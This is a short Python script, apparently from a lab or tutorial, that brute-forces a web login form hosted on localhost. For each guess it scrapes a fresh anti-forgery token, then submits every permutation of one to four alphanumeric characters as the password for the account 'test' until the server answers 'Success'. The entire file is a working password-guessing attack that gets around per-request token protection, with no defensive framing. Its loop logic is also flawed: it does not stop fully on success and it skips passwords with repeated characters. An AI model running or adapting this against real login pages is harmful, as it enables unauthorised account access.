import time
import requests
import itertools
from bs4 import BeautifulSoup

matriz = "0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ"

session = requests.Session()

session.headers.update({
    "User-Agent": "Mozilla/5.0"
})


def get_token():

    response = session.get('http://localhost/flood/video2/')
    response.raise_for_status()

    soup = BeautifulSoup(response.text, "html.parser")

    token_input = soup.find("input", {"name": "token"})
    if not token_input or "value" not in token_input.attrs:
        raise Exception("Token not found")
    
    token = token_input["value"]
    
    return token

# make post request
def post(url,payload):
    return session.post(url,data=payload)

# create password with 1, 2, 3 and 4 characters
for size in range(1,5):
    for combination in itertools.permutations(matriz, size):

        token=get_token()

        password = "".join(combination)
        print("Trying password: "+password)
        response=post("http://localhost/flood/video2/post.php",{
            "token": token,
            "login": "test",
            "password": password
        })
        print(response.text)
        if response.text=="Success":
            print("Logged with password: "+password)
            break